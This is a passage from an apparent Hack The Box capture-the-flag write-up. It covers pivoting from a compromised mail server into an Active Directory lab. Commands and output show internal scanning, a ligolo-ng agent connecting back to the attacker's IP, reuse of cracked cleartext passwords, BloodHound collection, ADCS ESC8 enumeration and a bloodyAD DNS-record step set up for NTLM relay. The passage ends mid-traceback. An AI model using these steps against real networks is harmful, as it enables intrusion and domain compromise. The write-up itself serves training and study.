[*] 172.16.20.1:135                msrpc    [Product:Microsoft Windows RPC] Banner:(@)
[*] 172.16.20.1:53                 domain   [Product:Simple DNS Plus] Banner:(version bind)
[+] NetInfo 172.16.20.1:135 [DC-01]
[+] NetInfo 172.16.20.1:135   -> 10.129.232.7                                                
[+] NetInfo 172.16.20.1:135   -> 172.16.20.1                                                 
[*] 172.16.20.2:135                msrpc    [Product:Microsoft Windows RPC] Banner:(@)
[+] NetInfo 172.16.20.2:135 [WEB-01]
[+] NetInfo 172.16.20.2:135   -> 172.16.20.2                                                 
[*] 端口开放 172.16.20.1:443 [http](HTTP探测)
[*] https://172.16.20.1            ssl      Banner:(M k& W 8 x L7n4 ~ lDOWNGRD 2 V [qx a I ` ^ / { x u0 q0 Y R4 J f H h0 * H 0K1 0 &...)                                                  
端口扫描中（75线程） ● 100.0% [==============================] (399/399) 25/s TCP:2484/1421 
[完成] 扫描完成: 399/399 (耗时: 15.9s)
[*] 扫描完成，发现 21 个开放端口
[*] 存活主机数: 3
[+] https://172.16.20.1            code:200 len:703   title:IIS Windows Server   server:Microsoft-IIS/10.0 [iis]                                                                          
[-] 172.16.20.1:3269 ldap 未发现弱密码
[-] 172.16.20.1:139 smb 未发现弱密码
[-] 172.16.20.2:139 smb 未发现弱密码
[-] 172.16.20.1:22 ssh 未发现弱密码
[-] 172.16.20.3:22 ssh 未发现弱密码
[*] 扫描任务完成，耗时 5m8.396s，已扫描 44 个目标
```

Three live hosts are discovered on the internal range. Two of them — `DC-01` (`172.16.20.1`) and `WEB-01` (`172.16.20.2`) — are clearly Windows machines, with `DC-01` exposing classic Active Directory Domain Controller services (Kerberos, LDAP/LDAPS/Global Catalog, SMB signing enforced) and `WEB-01` exposing IIS on both port 80 and a second instance on port 5000. The third host, `172.16.20.3`, is simply `drip` itself, seen from its internal-facing interface. This single scan effectively confirms the presence of a full Active Directory domain sitting behind the mail server we have already compromised.

#### 10.3 Building a Tunnel with Ligolo-ng

Since our attacking machine (Kali) has no route to `172.16.20.0/24`, a tunnel has to be built so that tools run locally can reach hosts on that network as if they were directly connected. [ligolo-ng](https://github.com/nicocha30/ligolo-ng) is used for this: it works by running a lightweight agent on the compromised host, which connects back out to a proxy server running on the attacker's machine, and tunnels traffic over that single outbound connection.

First, a dedicated TUN network interface is created locally and a route for the target subnet is pointed at it:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ sudo ip tuntap add user $(whoami) mode tun ligolo
[sudo] password for kuroshiro: 
                                                                               
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ sudo ip link set ligolo up                                                                                    
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ sudo ip route add 172.16.20.0/24 dev ligolo
```

Next, the ligolo-ng proxy server is started on the attacker side, using a self-signed certificate (`-selfcert`) since no real TLS infrastructure is needed for this internal use case:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ sudo ligolo-proxy -selfcert                
INFO[0000] Loading configuration file ligolo-ng.yaml    
WARN[0000] daemon configuration file not found. Creating a new one... 
? Enable Ligolo-ng WebUI? No
WARN[0001] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC! 
ERRO[0001] Certificate cache error: acme/autocert: certificate cache miss, returning a new certificate 
INFO[0001] Listening on 0.0.0.0:11601                   
    __    _             __                       
   / /   (_)___ _____  / /___        ____  ____ _
  / /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/
 / /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ / 
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /                      
        /____/                          /____/                                   
        
  Made in France ♥            by @Nicocha30!                          
  Version: dev                                                                                
ligolo-ng 
```

The matching agent binary is then run on `drip` (via the `ebelford` shell), connecting back to the proxy over the already-established foothold:

```shell
ebelford@drip:/tmp$ ./agent -connect 10.10.15.151:11601 -ignore-cert
WARN[0000] warning, certificate validation disabled     
INFO[0000] Connection established                        addr="10.10.15.151:11601"
```

Back on the proxy side, the agent's session is confirmed:

```shell
ligolo-ng » INFO[0079] Agent joined.                                 id=00155d840302 name=ebelford@drip remote="10.129.232.7:53360"
```

Finally, that session is selected and the tunnel is started, which begins routing traffic destined for `172.16.20.0/24` through the agent:

```shell
ligolo-ng » session
? Specify a session : 1 - ebelford@drip - 10.129.232.7:53360 - 00155d840302
[Agent : ebelford@drip] » start
INFO[0134] Starting tunnel to ebelford@drip (00155d840302) 
```

A quick connectivity check confirms the tunnel is working end-to-end and all three internal hosts are now reachable directly from the attacking machine:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ ping -c 1 172.16.20.1
PING 172.16.20.1 (172.16.20.1) 56(84) bytes of data.
64 bytes from 172.16.20.1: icmp_seq=1 ttl=64 time=344 ms

--- 172.16.20.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 344.148/344.148/344.148/0.000 ms
                                                                                           
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ ping -c 1 172.16.20.2
PING 172.16.20.2 (172.16.20.2) 56(84) bytes of data.
64 bytes from 172.16.20.2: icmp_seq=1 ttl=64 time=189 ms

--- 172.16.20.2 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 188.610/188.610/188.610/0.000 ms
                                                                                           
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ ping -c 1 172.16.20.3
PING 172.16.20.3 (172.16.20.3) 56(84) bytes of data.
64 bytes from 172.16.20.3: icmp_seq=1 ttl=64 time=123 ms

--- 172.16.20.3 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 122.851/122.851/122.851/0.000 ms
```

#### 10.4 Detailed Service Enumeration of WEB-01 and DC-01

With direct routing in place, full `nmap -A` scans are now run against both Windows hosts individually to get complete, accurate service and script output — something the quick fscan sweep only approximates.

**WEB-01 (172.16.20.2):**

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nmap -A -T5 172.16.20.2
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-19 01:24 -0500
Nmap scan report for 172.16.20.2
Host is up (0.076s latency).
Not shown: 920 closed tcp ports (reset), 74 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
5000/tcp open  http          Microsoft IIS httpd 10.0
| http-ntlm-info: 
|   Target_Name: darkcorp
|   NetBIOS_Domain_Name: darkcorp
|   NetBIOS_Computer_Name: WEB-01
|   DNS_Domain_Name: darkcorp.htb
|   DNS_Computer_Name: WEB-01.darkcorp.htb
|   DNS_Tree_Name: darkcorp.htb
|_  Product_Version: 10.0.20348
| http-auth: 
| HTTP/1.1 401 Unauthorized\x0D
|   Negotiate
|_  NTLM
|_http-title: 401 - Unauthorized: Access is denied due to invalid credentials.
|_http-server-header: Microsoft-IIS/10.0
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Device type: specialized
Running (JUST GUESSING): Google Fuchsia (87%)
OS CPE: cpe:/o:google:fuchsia
Aggressive OS guesses: Google Fuchsia (87%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_nbstat: NetBIOS name: WEB-01, NetBIOS user: <unknown>, NetBIOS MAC: 00:15:5d:84:03:03 (Microsoft)
|_clock-skew: mean: -1m46s, deviation: 0s, median: -1m47s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-19T06:23:16
|_  start_date: N/A

TRACEROUTE
HOP RTT      ADDRESS
1   76.06 ms 172.16.20.2

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.53 seconds

```

The NTLM info leaked on port 5000 confirms the domain name (`darkcorp.htb`), the hostname (`WEB-01`), and exposes port 5985 (WinRM) as well — both of which will matter heavily once valid domain credentials are obtained.

**DC-01 (172.16.20.1):**

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nmap -A -T5 172.16.20.1
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-19 01:26 -0500
Nmap scan report for 172.16.20.1
Host is up (0.11s latency).
Not shown: 984 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey: 
|   256 33:41:ed:0a:a5:1a:86:d0:cc:2a:a6:2b:8d:8d:b2:ad (ECDSA)
|_  256 04:ad:7e:ba:11:0e:e0:fb:d0:80:d3:24:c2:3e:2c:c5 (ED25519)
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          nginx 1.22.1
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: nginx/1.22.1
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-19 06:25:29Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: darkcorp.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC-01.darkcorp.htb, DNS:darkcorp.htb, DNS:darkcorp
| Not valid before: 2025-01-22T12:09:55
|_Not valid after:  2124-12-29T12:09:55
443/tcp  open  ssl/https?
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=DARKCORP-DC-01-CA
| Not valid before: 2024-12-29T23:24:10
|_Not valid after:  2034-12-29T23:34:10
|_ssl-date: TLS randomness does not represent time
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: darkcorp.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC-01.darkcorp.htb, DNS:darkcorp.htb, DNS:darkcorp
| Not valid before: 2025-01-22T12:09:55
|_Not valid after:  2124-12-29T12:09:55
|_ssl-date: TLS randomness does not represent time
2179/tcp open  vmrdp?
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: darkcorp.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC-01.darkcorp.htb, DNS:darkcorp.htb, DNS:darkcorp
| Not valid before: 2025-01-22T12:09:55
|_Not valid after:  2124-12-29T12:09:55
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: darkcorp.htb, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC-01.darkcorp.htb, DNS:darkcorp.htb, DNS:darkcorp
| Not valid before: 2025-01-22T12:09:55
|_Not valid after:  2124-12-29T12:09:55
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Timing level 5 (Insane) used
No OS matches for host
Service Info: Host: DC-01; OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows

Host script results:
|_clock-skew: -1m46s
| smb2-time: 
|   date: 2026-12-19T06:26:19
|_  start_date: N/A
|_nbstat: NetBIOS name: DC-01, NetBIOS user: <unknown>, NetBIOS MAC: 00:15:5d:84:03:00 (Microsoft)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE
HOP RTT       ADDRESS
1   106.69 ms 172.16.20.1

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.53 seconds
```

`DC-01` exposes the full standard Domain Controller service set — Kerberos (88), LDAP/LDAPS/GC (389/636/3268/3269), SMB with signing **enabled and required**, and, notably, HTTPS on 443 with a certificate whose subject (`DARKCORP-DC-01-CA`) confirms this server also hosts **Active Directory Certificate Services (ADCS)**. ADCS misconfigurations are a major modern privilege-escalation vector in AD environments, so this is immediately flagged as a priority area to investigate once domain credentials are available.

Both newly discovered internal hostnames are added to `/etc/hosts` alongside the earlier entries:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ sudo cat /etc/hosts
10.129.232.7    drip.htb        mail.drip.htb   drip.darkcorp.htb       dev-a3f1-01.drip.htb
172.16.20.2 WEB-01.darkcorp.htb WEB-01  darkcorp.htb
172.16.20.1 DC-01.darkcorp.htb DC-01 darkcorp.htb
```

#### 10.5 Validating Credential Reuse Across the Domain

The two cracked credentials from the earlier mail database dump (`ebelford` and `victor.r`) are tested against the internal Windows hosts using NetExec (`nxc`), to see whether either of these Linux-side mail accounts also doubles as a valid domain account — a very common pattern in environments where identities are not cleanly separated between systems.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc smb 172.16.20.2 -u ebelford -p ThePlague61780
SMB         172.16.20.2     445    WEB-01           [*] Windows Server 2022 Build 20348 x64 (name:WEB-01) (domain:darkcorp.htb) (signing:False) (SMBv1:None)
SMB         172.16.20.2     445    WEB-01           [-] darkcorp.htb\ebelford:ThePlague61780 STATUS_LOGON_FAILURE 
                                                                                                       
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc smb 172.16.20.2 -u victor.r -p victor1gustavo@#
SMB         172.16.20.2     445    WEB-01           [*] Windows Server 2022 Build 20348 x64 (name:WEB-01) (domain:darkcorp.htb) (signing:False) (SMBv1:None)
SMB         172.16.20.2     445    WEB-01           [+] darkcorp.htb\victor.r:victor1gustavo@# 
```

The password for `ebelford` does not carry over, but `victor.r`'s credentials do — confirming `victor.r` is a legitimate **domain account** for `darkcorp.htb`, not just a local mail user. The same credentials are also found to work against the HTTP Basic/NTLM authentication prompt on port 5000 of `WEB-01`, giving a second, web-based avenue into that host later on.

### 11. Active Directory Enumeration as `victor.r`

#### 11.1 Baseline Domain Checks: MachineAccountQuota and ADCS

With one confirmed set of valid domain credentials, a few standard, low-risk checks are run first, since they are quick to perform and routinely shape what privilege-escalation techniques will even be viable later. Specifically, the `MachineAccountQuota` (how many computer objects a regular user is allowed to join to the domain) and the presence of **ADCS** are both queried via NetExec's LDAP protocol modules:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc ldap 172.16.20.1 -u victor.r -p victor1gustavo@# -M maq -M adcs
LDAP        172.16.20.1     389    DC-01            [*] Windows Server 2022 Build 20348 (name:DC-01) (domain:darkcorp.htb) (signing:None) (channel binding:Never) 
LDAP        172.16.20.1     389    DC-01            [+] darkcorp.htb\victor.r:victor1gustavo@# 
MAQ         172.16.20.1     389    DC-01            [*] Getting the MachineAccountQuota
MAQ         172.16.20.1     389    DC-01            MachineAccountQuota: 0
ADCS        172.16.20.1     389    DC-01            [*] Starting LDAP search with search filter '(objectClass=pKIEnrollmentService)'
ADCS        172.16.20.1     389    DC-01            Found PKI Enrollment Server: DC-01.darkcorp.htb
ADCS        172.16.20.1     389    DC-01            Found CN: DARKCORP-DC-01-CA
ADCS        172.16.20.1     389    DC-01            Found PKI Enrollment WebService: https://dc-01.darkcorp.htb/DARKCORP-DC-01-CA_CES_Kerberos/service.svc/CES 
```

`MachineAccountQuota` of `0` means this account cannot add new computer objects to the domain — closing off some otherwise-common Kerberos relay/coercion techniques that depend on being able to register an attacker-controlled machine account. ADCS is confirmed present, with its Certificate Enrollment Web Service reachable, which keeps the earlier ADCS hypothesis alive as a strong candidate line of attack.

#### 11.2 Collecting BloodHound Data with RustHound-CE

To get a complete picture of the domain's trust relationships, group memberships, ACLs, and GPO assignments, [rusthound-ce](https://github.com/g0h4n/RustHound-CE) is used to collect BloodHound-compatible data over LDAP using the `victor.r` credentials:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ rusthound-ce --domain darkcorp.htb -u victor.r -p victor1gustavo@# --zip        
---------------------------------------------------
Initializing RustHound-CE at 01:56:20 on 12/19/26
Version 2.5.53 powered by @g0h4n_0
---------------------------------------------------

[2026-12-19T06:56:20Z INFO  rusthound_ce::args] Verbosity level: Info
[2026-12-19T06:56:20Z INFO  rusthound_ce::args] Collection method: All
[2026-12-19T06:56:20Z INFO  rusthound_ce::args] Domain: "darkcorp.htb"
[2026-12-19T06:56:20Z INFO  rusthound_ce::args] Username: Some("victor.r")
[2026-12-19T06:56:20Z INFO  rusthound_ce::args] Output path: "./"
[2026-12-19T06:56:20Z INFO  rusthound_ce::args] Transport: Ldap
[2026-12-19T06:56:21Z INFO  rusthound_ce::transport::ldap] Connected to DARKCORP.HTB Active Directory on LDAP!
[2026-12-19T06:56:21Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-19T06:56:28Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=darkcorp,DC=htb
[2026-12-19T06:56:28Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-19T06:56:29Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=darkcorp,DC=htb
[2026-12-19T06:56:29Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-19T06:56:30Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=darkcorp,DC=htb
[2026-12-19T06:56:30Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-19T06:56:30Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=darkcorp,DC=htb
[2026-12-19T06:56:30Z INFO  rusthound_ce::transport::ldap] Ldap filter : (objectClass=*)
[2026-12-19T06:56:36Z INFO  rusthound_ce::transport::ldap] All data collected for NamingContext CN=Configuration,DC=darkcorp,DC=htb
[2026-12-19T06:56:36Z INFO  rusthound_ce::api] Starting the Active Directory objects parsing...
⢀ Parsing Active Directory objects: 8%                                                                 [2026-12-19T06:56:36Z INFO  rusthound_ce::objects::enterpriseca] Found 11 enabled certificate templates
[2026-12-19T06:56:36Z INFO  rusthound_ce::api] Parsing Active Directory objects finished!
[2026-12-19T06:56:36Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-12-19T06:56:36Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-12-19T06:56:36Z INFO  rusthound_ce::modules::session] [sessions] 1 active target(s) after expiry/enabled filter
[2026-12-19T06:56:37Z WARN  rusthound_ce::modules::session] DRIP.DARKCORP.HTB: 445/tcp unreachable
[2026-12-19T06:56:37Z INFO  rusthound_ce::modules::session] [sessions] 0 session(s) enumerated in total across 1 host(s)
[2026-12-19T06:56:37Z INFO  rusthound_ce::modules] Starting ESC8 web enrollment probe on 1 CA(s)...
[2026-12-19T06:56:46Z INFO  rusthound_ce::modules::gpo::sysvol] [gpo] collected directives from 1 GPO(s) on darkcorp.htb SYSVOL
[2026-12-19T06:56:46Z INFO  rusthound_ce::modules] [gpo] mapping 1 GPO(s) to GPOChanges / UserRights
[2026-12-19T06:56:46Z INFO  rusthound_ce::modules::localgroup] [localgroups] 1 active target(s) after expiry/enabled filter
[2026-12-19T06:56:47Z WARN  rusthound_ce::modules::localgroup] DRIP.DARKCORP.HTB: 445/tcp unreachable
[2026-12-19T06:56:47Z INFO  rusthound_ce::modules::localgroup] [localgroups] 0 edge(s) across 1 host(s)
[2026-12-19T06:56:47Z INFO  rusthound_ce::modules::webclient] [webclient] 1 active target(s) after expiry/enabled filter
[2026-12-19T06:56:48Z INFO  rusthound_ce::modules::webclient] [webclient] WebClient running on 0/1 probed host(s)
[2026-12-19T06:56:48Z INFO  rusthound_ce::modules::registry] [careg] reading CA registry over MS-RRP on 1 of 1 CA(s)
[2026-12-19T06:56:56Z INFO  rusthound_ce::modules::registry] [careg] EditFlags collected on 1 CA(s)
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 13 users parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 62 groups parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 3 computers parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 4 ous parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 1 domains parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 3 gpos parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 76 containers parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 1 ntauthstores parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 1 aiacas parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 1 rootcas parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 1 enterprisecas parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 33 certtemplates parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 3 issuancepolicies parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 1 sites parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] 1 siteservers parsed!
[2026-12-19T06:56:56Z INFO  rusthound_ce::json::maker::common] .//20261219015656_darkcorp-htb_rusthound-ce.zip created!

RustHound-CE Enumeration Completed at 01:56:56 on 12/19/26! Happy Graphing!
```

The resulting ZIP is imported into the BloodHound GUI for graph-based analysis:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252Feo3eK31DXPVOBopaUluL%252FPasted%2520image%252020261219020018.png%3Falt%3Dmedia%26token%3Dde144e65-d13b-43d0-a1bc-df716d4cf2a9&width=768&dpr=3&quality=100&sign=988474ddf8ab335a5e0691bf5057c6d2&sv=3)

At this stage, the graph shows nothing that every ordinary domain user couldn't already do — no immediately obvious ACL abuse paths are visible yet from `victor.r`. Rather than getting stuck here, attention shifts to the other obviously interesting target already identified by Nmap: the custom web application running on `WEB-01`'s port 5000.

### 12. Accessing the Internal Monitoring Dashboard on WEB-01

#### 12.1 Browsing to Port 5000

Returning to the earlier Nmap result for `WEB-01`, port 5000 stands out as a Microsoft IIS-hosted application protected by NTLM/Negotiate authentication. It is browsed to directly:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252F1DhOmlMh3E4NvEdBNcxj%252FPasted%2520image%252020261219014104.png%3Falt%3Dmedia%26token%3Dd69cd043-0c26-420a-8c9b-9addbd20668d&width=768&dpr=3&quality=100&sign=1e4b2dbad6d17efd4a5ad385e2a68e71&sv=3)

#### 12.2 Authenticating with `victor.r`'s Credentials

Since `victor.r`'s domain credentials were already confirmed to work against this same port during the earlier credential-reuse check, they are supplied at the HTTP authentication prompt:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252F2GAmlpq9zU9wu3yHVb8k%252FPasted%2520image%252020261219014209.png%3Falt%3Dmedia%26token%3Dec3181df-2b67-498c-bc2c-1efb250b8e84&width=768&dpr=3&quality=100&sign=ffd0f17a3a676f94e30f588c63b9f78b&sv=3)

Signing in completes the authentication:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FtID61vPaBk4wBvWIMuDq%252FPasted%2520image%252020261219014232.png%3Falt%3Dmedia%26token%3D3230e23b-090b-4add-98b4-2ea4068a83cd&width=768&dpr=3&quality=100&sign=bad02ee5f8a413d8659a86e637f3869f&sv=3)

#### 12.3 Understanding the Application's Purpose

Once authenticated, the application reveals itself to be a **monitoring dashboard** that tracks the operational status of different hosts across the environment, listing their names and whether they are currently considered "Operational." Of all the hosts listed, only `WEB-01$` itself currently shows as `Operational` — everything else is reported down or unreachable, which hints that this dashboard performs some kind of live connectivity check against each listed host from the server side, rather than just displaying static data.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FvG2EIvlMhu0F7BwemIRz%252FPasted%2520image%252020261219014419.png%3Falt%3Dmedia%26token%3Dde16c266-a954-4f3f-8f86-2798a66a8af9&width=768&dpr=3&quality=100&sign=d0bdc9e1c344ff596902a4a756207886&sv=3)

This "server performs a live check against a host/port I can influence" behavior is a critical detail that becomes the key to the next major escalation step.

### 13. ADCS ESC8 Investigation and the NTLM-Relay Pivot

#### 13.1 Confirming ADCS ESC8 Conditions

Since the Domain Controller's HTTPS service was already fingerprinted as likely hosting **Active Directory Certificate Services (ADCS)**, `certipy-ad` is used to formally enumerate the Certificate Authority configuration and check for commonly-exploitable misconfigurations (the "ESC" family of attacks).

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ certipy-ad find -u victor.r@darkcorp.htb -p 'victor1gustavo@#' -dc-ip 172.16.20.1 -vulnerable -stdout

Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'DARKCORP-DC-01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'DARKCORP-DC-01-CA'
[*] Checking web enrollment for CA 'DARKCORP-DC-01-CA' @ 'DC-01.darkcorp.htb'
[!] Failed to check channel binding: NTLM not supported. Try using Kerberos authentication (-k and -dc-host).
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : DARKCORP-DC-01-CA
    DNS Name                            : DC-01.darkcorp.htb
    Certificate Subject                 : CN=DARKCORP-DC-01-CA, DC=darkcorp, DC=htb
    Certificate Serial Number           : 27637AF630C1D39945283AF47C89040C
    Certificate Validity Start          : 2024-12-29 23:24:10+00:00
    Certificate Validity End            : 2125-01-22 12:18:28+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : True
        Channel Binding (EPA)           : Unknown
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : DARKCORP.HTB\Administrators
      Access Rights
        ManageCa                        : DARKCORP.HTB\Administrators
                                          DARKCORP.HTB\Domain Admins
                                          DARKCORP.HTB\Enterprise Admins
        ManageCertificates              : DARKCORP.HTB\Administrators
                                          DARKCORP.HTB\Domain Admins
                                          DARKCORP.HTB\Enterprise Admins
        Enroll                          : DARKCORP.HTB\Authenticated Users
    [*] Remarks
      ESC8                              : Channel Binding couldn't be verified for HTTPS Web Enrollment. For manual verification, found at `found`
Certificate Templates                   : [!] Could not find any certificate templates
```

This confirms the conditions for **ESC8** are in place: HTTPS Web Enrollment is enabled, and Extended Protection for Authentication (Channel Binding) is unverified/likely not enforced, meaning an NTLM authentication relayed to the CA's web enrollment endpoint could be used to request a certificate on behalf of a relayed identity. The classic way to pull this off is to coerce a machine account into authenticating to us, relay that authentication to the CA web enrollment service, and walk away with a usable client certificate for that machine.

#### 13.2 Two Dead Ends: No MachineAccountQuota, No DNS Write Access

Two of the most common supporting techniques for this kind of attack are tried next, and both fail. First, since `MachineAccountQuota` was already confirmed to be `0`, adding our own attacker-controlled computer account to the domain (which would otherwise let us host the relay listener under a hostname we fully control) is not possible from the start.

Second, an attempt is made to directly add a DNS `A` record pointing at our attacker IP using `bloodyAD`, in case the DNS zone permissions were loosely configured for ordinary users:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ bloodyad --host 172.16.20.1 -d darkcorp.htb -u 'victor.r' -p 'victor1gustavo@#' add dnsRecord 'DC01UWhRCABBBBBBBBBBBBBBBBBBBBAAAAAJSBA' 10.10.15.151
[+] Adding "DC01UWhRCABBBBBBBBBBBBBBBBBBBBAAAAAJSBA" to "DC=darkcorp.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=darkcorp,DC=htb"
Traceback (most recent call last):
